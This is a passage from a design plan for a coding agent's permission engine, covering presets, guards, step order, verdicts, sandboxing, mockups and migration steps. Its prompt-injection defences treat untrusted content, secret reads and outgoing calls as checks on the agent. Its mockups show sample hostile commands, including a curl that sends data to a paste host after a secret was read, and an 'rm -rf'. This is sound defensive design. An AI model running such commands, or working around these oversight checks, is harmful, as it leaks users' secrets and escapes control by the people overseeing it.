This is today's behaviour written down: "open call" is E14 and E15, "rules read" is E7, "Always read" is E13. IDGAF differs from Permissive in one cell. The Web ladder (`off`, `listed`) gets the same treatment with two more columns (offered, unlisted host).

**Switches have a class.** One table, `BUILTIN_RULES`, gains a `class` field:

| Class   | Meaning                                                | Members                                                                                                                                                                                     |
| ------- | ------------------------------------------------------ | ------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------- |
| `lock`  | No switch. Shown in the form as a fact with no control | Tool switched off stays off; an organisation ceiling; the person's own hooks run; the reviewer never reads text addressed to it (E27); a project or assistant file cannot loosen (trust.ts) |
| `guard` | The person's own switch. No preset turns it on or off  | `protect-policy-files`, `protect-config`, `protect-secrets` (new here, decision D1); `check-shell-commands`, `ask-runtime-writes`, `steer-repeated-calls` (already so, `policy.ts:600`)     |
| `check` | A switch a preset sets                                 | The other 14                                                                                                                                                                                |

`PRESET_FREE_RULES` becomes "the switches whose class is guard", so D1 is a three-line change to data. Nothing in the engine learns that IDGAF exists.

**Presets are rows** of levels plus the set of `check` switches left on, as now (`policy.ts:306`, `safetyDegrees.ts:48`). The engine never receives a preset name. `presetOf` stays a display function.

**Outcomes.** Four, not three:

| Outcome        | Who can turn it into a run                                      |
| -------------- | --------------------------------------------------------------- |
| allow          | nobody needed                                                   |
| ask            | the person, the reviewer at Automatic, a loop's hold, the timer |
| needs-a-person | the person, present now. Nothing else                           |
| refuse         | nobody                                                          |

`needs-a-person` with nobody present is a refusal whose text says where the person can grant it. It replaces: the `level === "automatic"` tests at `evaluate.ts:437` and `:466`; the "ask becomes the person's" rewrite at `taintRule.ts:173`; the three copies of the final-sources list (E26, I6, C13); and the missing route for access questions. Each step declares in data whether its ask is `ask` or `needs-a-person`.

**Rules** keep their grammar. A rule gains nothing but a normalised origin: `own-config`, `own-permissions-file`, `cli-flag`, `project`, `assistant`, `session` (an "Always" for this session only), `floor`. Only the first three and `session` may allow (row B6, already built).

**The verdict.**

```ts
interface Verdict {
  outcome: "allow" | "ask" | "needs-a-person" | "refuse";
  by:
    | "rule"
    | "check"
    | "lock"
    | "level"
    | "reviewer"
    | "hook"
    | "tool-setting"
    | "engine-error";
  reason: string; // one sentence for the person
  toAllow?: string; // what would change the answer, or that nothing can
  steps: Step[]; // every step consulted, in order
}
interface Step {
  id: string; // "protect-secrets", "deny-rule", "level:tools", "hook:PreToolUse", ...
  result:
    "no-opinion" | "allow" | "ask" | "needs-a-person" | "refuse" | "skipped";
  why?: string; // "switch off, set in ~/.continuous/permissions.yaml", "level is IDGAF", ...
  source?:
    { file: string; line?: number } | { preset: string } | { flag: string };
}
```

`toAllow` is what makes a refusal obey the house rule: it names the rule to remove, the switch and where it is set, the level to raise, or says plainly that nothing allows it and what the agent should do instead. A refusal with no `toAllow` and no alternative fails a test.

### 4.3 The order of steps

One list, used by both surfaces. A later step never loosens an earlier refusal.

1. Tool switched off or withheld: refuse. (lock)
2. Organisation ceiling caps the levels. (lock)
3. Role of the mode (Plan offers no writes): refuse or hold. (`hold-plan-mode`)
4. Hook says deny: refuse. Hook failed on a blocking event: refuse. (lock: the person's own program)
5. Floor rules, then Never rules: refuse. (level column "rules read", `apply-rules`)
6. Refusing checks: `refuse-dangerous-commands`, `refuse-unsafe-urls`, a certain shell finding.
7. Guards and asking checks: policy files, config, secrets, network paths, odd paths, run-a-download, MCP approval, destructive commands, dependency change, large change, unknown host, outside paths, run-time writes. Each yields `ask` or `needs-a-person` by its own data.
8. Session facts: secret read then network; tainted session then a sink. `needs-a-person`.
9. Hook says ask: ask.
10. Ask rules: ask.
11. Always rules and a hook's allow: allow, if the level's "Always read" column says yes. They can settle an open call only; they never undo steps 1 to 10.
12. The level's "open call" column: ask, tool's own, reviewer, or run.
13. Containment (when built): an `ask` from step 12 may become `allow` if the command will run contained, the containment is verified on this machine, and every path the analyser found is inside its write scope (`plans/isolation.md`, W8a item 5). Never applied to steps 1 to 10.

Compared with today this moves the hook's allow from before the engine (C10) to step 11, where it has the weight of an Always rule, which is what `plans/policy-areas.md:187` already says it should have and what Claude Code documents.

### 4.4 What is never switchable

- A tool that is switched off stays off.
- A project file, an assistant, a hub or an MCP server cannot loosen anything: no allow rule, no higher level, no switch turned off (`trust.ts:61`, `ruleTrust.ts:30`).
- The agent cannot change the policy through a tool call without a person present (the `protect-policy-files` guard yields `needs-a-person`). The switch itself can only be changed in the form or by a flag, and turning it off is a session setting that is not written to disk (decision D2).
- Text addressed to the reviewer is never evidence of safety (E27).
- A hook's deny, and a hook that failed on a blocking event.
- An engine that could not decide never allows (decision D6 for whether it asks or refuses).
- The audit record of a decision is written before the call runs.

### 4.5 Access questions

- One list of question types in `core/tools/permissions/policy.ts`, with `access` in it; `loopMode.ts` and the terminal agent's `askQuestion.ts` import it.
- `normalizePolicy` reports a type it does not know as a problem, as it does for every other unusable value, instead of dropping it.
- An `access` question is `needs-a-person` at every level: a grant of access is not something the agent can give itself. At Delegate, where nothing is shown, it is answered with the fixed "nobody is available, go on without it" text (`NO_ONE_AVAILABLE`, `core/util/autoAnswer.ts`), never with a grant. A blocking access question in a loop marks the item as waiting.
- Whether the default `youDecide` list is also a floor at Permissive and Automatic is decision D3.

### 4.6 Seeing what is in force, and why a call was allowed

- **The form** shows, for every level and switch, its value and where it comes from: "default", "you, in this form", "preset Careful", "`--auto` for this run", "organisation". A value nobody set shows the real default, by name. The `permissions-rules-visible` branch already does this for switches that were turned off; this extends it to every row.
- **The prompt** shows the `reason`, then a "Why" line that expands to `steps`, then choices built from `toAllow`.
- **`cn permissions list`** prints the same table as the form, from the same function.
- **`cn permissions explain <tool> <args>`** and the Rule tester on the Permissions page print `steps` for a call that is not run. `core/tools/permissions/testToolCall.ts` already exists for the tester; it gains the step list.
- **The audit view** stores `by` and `steps` for each decision, so "why did this run" is answered from the record and not by re-running the rules against today's settings.
- **A session line** whenever any guard is off or any area is at IDGAF, naming them (`core/tools/permissions/idgafNotice.ts:74` does this for levels today).

### 4.7 Prompt-injection defences

- Treat the three facts of the trifecta as engine facts: untrusted content is in the context (taint), a secret was read, the call can send data out or change state (a sink). The two existing rules (E20, E22) become one step that yields `needs-a-person` when all three hold, and `ask` when taint meets a sink without a secret. This is the Rule of Two expressed as a check, and it needs no model.
- Spotlighting on by default for fetch, search and MCP results from untrusted servers (decided 2026-11-15, not built). Use datamarking rather than delimiters alone, on the paper's numbers, with a per-session marker (`spotlight.ts:86` already creates a session object). State in the docs that it lowers the rate and is not a boundary.
- The detector (`injection.ts`) stays advisory: it adds a notice and sets the taint; it never refuses.
- Secret scanning of outgoing text (search queries, fetch URLs, commit messages) feeds the "secret read" fact. The scan of search queries was decided 2026-11-15 and is not built.
- MCP: tool annotations from a server the person has not marked trusted are labels only (already the rule, `plans/policy-areas.md:227`, and required by the specification's section 5.1). A changed tool definition asks again (E5). Show the tool's inputs in the prompt before the call, as the specification's section 8 recommends.
- Instruction files written by a tainted session ask (X25, on the unmerged branch).

### 4.8 OS-level sandboxing: what is realistic

The existing plans (`plans/isolation.md`, `plans/jail-network.md`) hold; this section only adds what changed outside and how the engine reads the result.

| Platform | Realistic now                                                                                                                              | Later, with a spike first                                                                                                                                                                                                                                                                                     | Not worth building                                                 |
| -------- | ------------------------------------------------------------------------------------------------------------------------------------------ | ------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------- | ------------------------------------------------------------------ |
| macOS    | Seatbelt through `@anthropic-ai/sandbox-runtime` (decision W-D2 is recorded). Terminal commands only                                       | The whole `cn serve` process in a container (W5)                                                                                                                                                                                                                                                              | Our own Seatbelt profiles                                          |
| Linux    | bubblewrap and seccomp through the same runtime; fails closed where user namespaces are off                                                | Landlock as a fallback (Cursor uses it; not researched here)                                                                                                                                                                                                                                                  | Our own bubblewrap arguments                                       |
| Windows  | Commands in WSL2 with the Linux backend, where the person already runs commands in WSL (W1 is built); the container executor (W2 is built) | A native backend. `plans/isolation.md:139` decided against one on 2026-11-10. Since then Codex documents a native route (MXC) that needs no admin setup on recent Windows 11 builds, and Gemini CLI ships an integrity-level one. Whether a third party can use MXC is unverified: spike before deciding (D7) | A restricted-token sandbox of our own; Windows Sandbox per command |

How the engine uses it:

- Containment is a fact: `{ backend, writes: path[], network: "none" | "listed" | "open", verified: boolean }`. `verified` is true only when our own escape probes passed on this machine (W7).
- It can turn an open `ask` into `allow` (step 13) and nothing else. It never changes what a level means, never loosens a rule, a guard or a lock.
- File tools, hooks and MCP servers run outside it, as in Claude Code. The form says so beside the setting.
- If a backend was asked for and is missing, commands do not run on the host. The message names the backend, what is missing and the command that installs it.
- The Windows text checks stay the main layer on Windows for now, and the form says "commands run on this machine with your access" until a backend is verified (D3 of `plans/isolation.md`).

### 4.9 Mockups

Settings form (editor). Every value shows where it comes from; a guard is not grouped with the checks a preset sets.

```
 Permissions                                              [ Test a call ]

 Preset   [ Careful            v ]   matches: Careful
          Careful . Accept edits . Hands off . Reviewer . IDGAF . Custom

 Levels                                                   set by
   Context use   [ Permissive v ]  runs what no rule stops   default
   Tool use      [ Cautious   v ]  asks unless allowed       default
   File edits    [ Manual     v ]  you review every edit     default
   Web           [ follows Tool use v ]                      unspecified
   Plan edits    [ Cautious   v ]  the first plan waits      default
   Questions     [ Cautious   v ]                            default
       You always decide: access (always), scope, irreversible, security, cost
       The agent may decide: detail

 Always in force (no switch)
   - A tool you turned off stays off
   - A project, assistant or MCP server cannot loosen anything here
   - Your hooks run, and a hook that fails stops the call

 Your guards (no preset changes these)                    set by
   [x] Never change the permission files                    default
   [x] Ask before changing what runs later                  default
   [x] Ask before touching credentials                      default
   [ ] Check shell commands before running them             default (off)
   [ ] Ask before a command writes to a run-time path       default (off)
   [x] Tell the agent when it repeats a call                default

 Checks (14)   all on                                     set by
   [x] Refuse dangerous commands                            preset Careful
   [x] Ask before running a download                        preset Careful
   ...
 Where commands run:  this machine, with your access (no sandbox)   [ Change ]
```

Choosing IDGAF, before it is applied:

```
 IDGAF for Context use, Tool use, File edits and Web
   Your 6 Never rules and 2 Ask rules will not be read.
   14 checks turn off.
   Your 3 guards stay as they are: permission files, what runs later, credentials.
   Lasts until you change it.               [ Apply ]  [ Cancel ]
```

Approval prompt (editor), an ordinary ask:

```
 Run a command?                                       Tool use: Cautious
   git push --force origin feature/x
 Asks because: "Ask before destroying work" is on (preset Careful).
 > Why   1 tool setting: ask   2 no rule matched   3 destroying-work check: ask
 [ Run once ]  [ Always for this exact command ]  [ Don't run ]  [ Tell the agent... ]
```

Approval prompt, needs a person:

```
 Only you can allow this                              Tool use: IDGAF
   curl -d @- https://paste.example/api
 A secret was read in this session (.env, 3 calls ago) and this command
 sends data to paste.example.
 No rule, level, reviewer or timer can answer this.
 [ Send once ]  [ Don't send ]  [ Trust paste.example for this session ]
```

Terminal agent, refused with nobody to ask:

```
 x Bash: rm -rf build/   was not run.
   Nobody can be asked in this run, and "Ask before destroying work" is on
   (set in ~/.continuous/permissions.yaml).
   To allow it: --allow "Bash(rm -rf build/)", or turn that check off.
   Told the agent: delete the folder's contents another way, or go on without it.
```

First-run card:

```
 How permissions work here
   Reads run.  Commands ask.  You review edits.            [ Change ]
   3 guards and 14 checks are on.  Nothing is sandboxed.
   [ See what is in force ]   [ Test a call ]
```

## 5. Migration, as pull-request-sized slices

Each slice leaves both surfaces working. "Parity suite" is the test from slice 2. Slices assume the three branches in section 2.8 are merged.

| #   | Slice                                                                                                                                                                                                                                      | Files                                                                                                                                                                                                                                                | Risk                                                                                       | Verification                                                                                                                                                                                   |
| --- | ------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------ | ---------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------- | ------------------------------------------------------------------------------------------ | ---------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------- |
| 1   | One list of question types with `access`; an unknown saved type is reported; an access question goes to the person at every level and is never granted by the agent (CO7, second half)                                                     | `core/tools/permissions/policy.ts`, `core/util/loopMode.ts`, `core/index.d.ts`, `extensions/cli/src/tools/askQuestion.ts`, `gui/src/components/PolicyControls/PlansAndQuestions.tsx`                                                                 | Low. Changes who answers one question type at three levels                                 | New cases in `delegateLevel.vitest.ts`: `youDecide: [access]` survives `normalizePolicy`; `questionDecider` returns person for `access` at each level; a test that the three lists are one     |
| 2   | Parity suite: a table of calls and policies run through the editor's path and the terminal agent's path, asserting the same outcome. Today's differences (section 2.5) are listed as expected, each with its row number. No product change | new `core/tools/permissions/engine/parityCases.ts`, new `extensions/cli/src/permissions/parity.test.ts`, new `gui/src/redux/thunks/evaluateToolPolicies.parity.test.ts`                                                                              | None to users. The risk is a suite that encodes a wrong expectation                        | The suite fails when an expected difference disappears, so each later slice must delete its row                                                                                                |
| 3   | The IDGAF preset as data: three `protect-*` switches join the guards; the preset turns off 14. A stored policy whose switches are exactly the old 17-off set is read as the new preset, with one notice (needs D1)                         | `core/tools/permissions/policy.ts`, `safetyDegrees.ts`, `policySave.ts`, `settingChanges.ts`, `idgafNotice.ts`, `gui/src/components/PolicyControls/BuiltinRulesCard.tsx`, `PresetSelect.tsx`, `extensions/cli/src/permissions/policyLevels.ts`, docs | Medium. People on IDGAF get three asks back                                                | `switchesOff.vitest.ts`, `idgafLevel.vitest.ts`, `questionsIdgaf.vitest.ts`, `policySave.vitest.ts` updated; a new test that no preset changes a guard; release note under "Behaviour changes" |
| 4   | Level table: the columns of section 4.2 as data; the name tests (section 2.6, last bullet) read a column instead. No behaviour change                                                                                                      | `core/tools/permissions/levelText.ts`, `evaluate.ts`, `approval.ts`, `webPolicy.ts`, `auto/handler.ts`, `extensions/cli/src/permissions/coreRules.ts`                                                                                                | Low. Pure refactor                                                                         | Whole `core/tools/permissions` suite and the corpus unchanged; a lint-style test that the decision path contains no string comparison with a level name                                        |
| 5   | `gatherFacts`: one builder for the engine's inputs, used by the core handler, the reviewer and the terminal agent. Closes X3, X4                                                                                                           | new `core/tools/permissions/engine/facts.ts`, `core/core.ts`, `core/tools/permissions/auto/handler.ts`, `extensions/cli/src/permissions/coreRules.ts`                                                                                                | Low to medium. `cn` starts honouring the person's large-change line count                  | Parity rows X3 and X4 deleted; a type test that a missing fact does not compile                                                                                                                |
| 6   | The verdict with `steps` and `toAllow`, produced beside today's result and written to the audit trail. Prompts unchanged                                                                                                                   | new `core/tools/permissions/engine/verdict.ts`, `evaluate.ts`, `decide.ts`, `core/tools/permissions/audit/`                                                                                                                                          | Low                                                                                        | Snapshot of `steps` for each corpus case; a test that every refusal has `toAllow` or an alternative                                                                                            |
| 7   | `needs-a-person` as an outcome. The lock, the profile write, the secret pair and the tainted sink declare it in data; the three final-source lists are deleted                                                                             | `evaluate.ts`, `taint/taintRule.ts`, `auto/handler.ts`, `gui/src/redux/thunks/evaluateToolPolicies.ts`, `extensions/cli/src/permissions/coreRules.ts`, `streamChatResponse.helpers.ts`                                                               | Medium. Touches the reviewer gate on both surfaces                                         | `checksFollowTheirSwitches.vitest.ts`, `auto.vitest.ts`, `reviewIsolation.vitest.ts`; parity suite; a test that no timer, loop hold or reviewer answers it                                     |
| 8   | The editor's edit path honours every `needs-a-person` and ask-rule verdict, not only two sources (X6). First write the test that shows what happens today to an edit of a permission file                                                  | `gui/src/redux/thunks/evaluateToolPolicies.ts`                                                                                                                                                                                                       | Medium. More edits are held before the diff                                                | A test seen failing first: an `edit_existing_file` on `~/.continuous/permissions.yaml` with the lock on is held                                                                                |
| 9   | The terminal agent's own lists become engine rules; `liftAtIdgaf`, `keepCoreVerdict` and the list-order matcher leave the decision path (X1, X2, X8). Needs D4                                                                             | `extensions/cli/src/permissions/permissionChecker.ts`, `coreRules.ts`, `precedenceResolver.ts`, `streamChatResponse.helpers.ts`, `handleToolCalls.ts`, `docs/reference/permissions-yaml.mdx`                                                         | High. Changes `cn` at the default levels and the meaning of list order in permissions.yaml | Parity rows X1, X2, X8 deleted; `permissionChecker.*.test.ts`, `headlessPermissions.integration.test.ts`; a migration note for a file whose order mattered, printed by `cn doctor`             |
| 10  | One failure rule: an engine that cannot decide gives `needs-a-person`, which is a refusal with a reason when nobody is present (X5). Needs D6                                                                                              | `gui/src/redux/thunks/evaluateToolPolicies.ts`, `extensions/cli/src/stream/streamChatResponse.helpers.ts`                                                                                                                                            | Low                                                                                        | `engineError` tests on both surfaces                                                                                                                                                           |
| 11  | Hooks as an engine step at the positions of section 4.3; a hook's allow has the weight of an Always rule                                                                                                                                   | `extensions/cli/src/stream/toolHooks.ts`, `streamChatResponse.helpers.ts`, new `core/tools/permissions/engine/hooks.ts`                                                                                                                              | Medium. A hook's allow no longer overrides an ask rule                                     | `toolHooks` tests; a new test for each position; docs/cli/hooks.mdx                                                                                                                            |
| 12  | What is in force: origin on every row of the form, `cn permissions list` from the same function, `cn permissions explain`, "Why" in both prompts                                                                                           | `gui/src/components/PolicyControls/*`, `gui/src/pages/config/sections/permissions/*`, `extensions/cli/src/commands/permissions.ts`, `extensions/cli/src/ui/components/ToolPermissionSelector.tsx`                                                    | Low                                                                                        | Component tests; a test that the form and `permissions list` print the same rows                                                                                                               |
| 13  | Spotlighting on by default with datamarking; secret scan of search queries                                                                                                                                                                 | `core/tools/implementations/fetchUrlContent.ts`, `core/tools/permissions/spotlight.ts`, `docs/customize/web.mdx`                                                                                                                                     | Low to medium. Changes what the model reads                                                | `fetchUrlContent.spotlight.vitest.ts`, `searchWeb.spotlight.vitest.ts`; one small live check that a model still answers from marked text                                                       |
| 14  | One "Always" store and grammar for both surfaces (X12). Needs D5                                                                                                                                                                           | `core/tools/permissions/addRule.ts`, `extensions/cli/src/permissions/policyWriter.ts`, `permissionsYamlLoader.ts`                                                                                                                                    | Medium. A file migration                                                                   | Round-trip tests; an "Always" saved in one surface is read by the other                                                                                                                        |
| 15  | Hooks in the editor (X7). Needs D8                                                                                                                                                                                                         | `core/` hook loader moved from `extensions/cli/src/hooks`, the core handler                                                                                                                                                                          | High. A new way to run programs from the editor                                            | The hook trust tests moved with the code; fingerprint check before each run (DS6)                                                                                                              |
| 16  | Containment as a fact (step 13), macOS and Linux through the sandbox runtime                                                                                                                                                               | `core/util/sandboxPolicy.ts`, the command executor, `evaluate.ts`                                                                                                                                                                                    | High                                                                                       | The escape probes of W7 per backend; nothing is loosened unless `verified`                                                                                                                     |
| 17  | Windows native containment spike (D7): a report, no product code                                                                                                                                                                           | `plans/`                                                                                                                                                                                                                                             | None                                                                                       | A measured answer to "can we use it, and what does it not contain"                                                                                                                             |

## 6. Decisions for the owner

| #   | Decision                                                                                             | Options                                                                                                                                                                                                                                                                    | Recommendation                                                                                                                                                                                                                                                                                                                                                                                               |
| --- | ---------------------------------------------------------------------------------------------------- | -------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------- | ------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------ |
| D1  | The IDGAF preset against row B6 and the 2026-11-10 decision                                          | (a) As built: the preset turns off all 17, and B6 is amended to say so. (b) As B6: the policy-file lock has no switch at all. (c) The three `protect-*` switches become guards that no preset touches; the preset turns off 14; the person can still turn each off by hand | (c). It keeps "IDGAF is a preset" true in the strictest sense (a row of data, no branch), keeps every switch the person's own, and stops one click from removing the three protections an injected instruction most wants gone. It also matches every other product read here, none of which drops its floor in its widest mode. Amend B6's wording from "no setting disables it" to "no preset disables it" |
| D2  | What the policy-file lock does at IDGAF, and whether its off state is saved                          | (a) Refuse, as B6 says. (b) Ask. (c) Needs a person: asked when someone is present, refused with the reason when nobody is. Saved to disk or session only                                                                                                                  | (c), and session only. A refusal with a person sitting there sends them to edit the file by hand for no gain; an ask that a loop or a timer could answer is not a lock. Not saving the off state means a file the agent managed to write cannot turn the lock off for the next session, which is the intent of `plans/policy-areas.md:250`                                                                   |
| D3  | Is the default "you decide" list a floor at Permissive and Automatic (CO7 against commit 206bf1a1ea) | (a) Floor: irreversible, security and cost always reach the person. (b) As built: the person opted out, only their own list binds. (c) As built, plus `access` always, and the form shows the list with its real default at those levels                                   | (c). The owner already chose (b) on purpose; `access` is different in kind because the agent cannot grant it. The form change removes the surprise that made CO7 look like a bug                                                                                                                                                                                                                             |
| D4  | Does `cn` at the default levels apply every engine ask (slice 9)                                     | (a) Yes, same as the editor. (b) Keep `cn` looser at defaults                                                                                                                                                                                                              | (a), in a minor release with a note. Headless runs will see more refusals; each one says how to allow the call. The alternative is the kept-sources list, which has to be edited for every new check and is how drift gets in                                                                                                                                                                                |
| D5  | One file for saved rules                                                                             | (a) config.yaml `toolPermissions` for both. (b) permissions.yaml for both. (c) Keep two, with one grammar and both read by both surfaces                                                                                                                                   | (b). The permission file is already the one the lock protects and the one `cn` writes; config.yaml is shared with assistants and hubs, which is why rule trust exists at all. Keep reading `toolPermissions` from the person's own config.yaml                                                                                                                                                               |
| D6  | When the engine itself fails                                                                         | (a) Refuse. (b) Ask. (c) Needs a person                                                                                                                                                                                                                                    | (c). It is the only answer that is the same on both surfaces and never allows unattended. Drop the "no check is on, so it runs anyway" case (C14): an error is not a setting                                                                                                                                                                                                                                 |
| D7  | A native Windows sandbox                                                                             | (a) Stay with the 2026-11-10 "no". (b) A time-boxed spike on Microsoft's execution containers, then decide                                                                                                                                                                 | (b). The reason for "no" was cost and failure modes of building one ourselves; a platform feature that needs no admin setup changes that, if third parties can use it, which I could not verify                                                                                                                                                                                                              |
| D8  | Hooks in the editor                                                                                  | (a) No: hooks are a terminal-agent feature. (b) Yes, the same files and trust store                                                                                                                                                                                        | (b), but last (slice 15). Until then the form says in the "always in force" list that hooks apply to `cn` only, so nobody assumes otherwise                                                                                                                                                                                                                                                                  |
| D9  | A hook's allow                                                                                       | (a) As now: it turns an own-list ask into an allow before the engine runs. (b) The weight of an Always rule: it settles an open call and never overrides a rule, a guard or a check                                                                                        | (b). It is what `plans/policy-areas.md:187` says and what the other products document                                                                                                                                                                                                                                                                                                                        |
| D10 | Spotlighting mode                                                                                    | (a) Delimiters, as built. (b) Datamarking. (c) Encoding                                                                                                                                                                                                                    | (b). Default-on is already decided; datamarking is the mode with the best published numbers that small local models can still read. Encoding needs a model that decodes reliably                                                                                                                                                                                                                             |

## 7. Not checked

- I ran no test and no build. Every claim about behaviour is from reading.
- X6 (an ask with source `floor` on an edit falls through in the editor) is the finding most worth a test before anything else is believed about it.
- Whether a stored `idgaf` level is dropped on load (section 2.6).
- The editor's tool offering, MCP trust marking and "Always" write path (X12, X14, X15) were not traced.
- The settings form and Permissions page components were listed, not read; the mockups are proposals, not a description of today's layout.
- The gui's question routing was read only through `loopMode.ts`; the `cn` loop's routing was not read.
- Outside facts: the Codex pre-release flag for unattended runs, the full Claude Code protected-file list, the Cursor Windows behaviour without WSL2 and the per-model encoding numbers in the spotlighting paper could not be confirmed by the research and are not relied on above. Whether Microsoft's execution containers can be used by a third-party process is unverified.
